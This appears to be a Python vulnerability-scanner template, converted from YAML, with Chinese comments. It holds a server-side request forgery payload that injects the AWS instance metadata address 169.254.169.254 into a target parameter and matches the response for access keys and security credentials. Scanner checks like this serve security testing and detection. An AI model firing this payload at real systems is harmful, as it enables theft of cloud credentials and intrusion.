# -*- coding: utf-8 -*-
# POC: SSRF-AWS云元数据泄露  [severity: high]
# 源文件: ssrf-aws-metadata.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'ssrf-aws-metadata',
 'info': {'name': 'SSRF-AWS云元数据泄露', 'author': 'vuln4', 'severity': 'high', 'tags': 'ssrf'},
 'http': [{'method': 'GET',
           'path': ['{{TargetURL}}?{{param}}=http://169.254.169.254/latest/meta-data/'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'regex',
                         'part': 'body',
                         'regex': ['ami-id|instance-id|secret-access-key|AccessKeyId|security-credentials']}]}]}
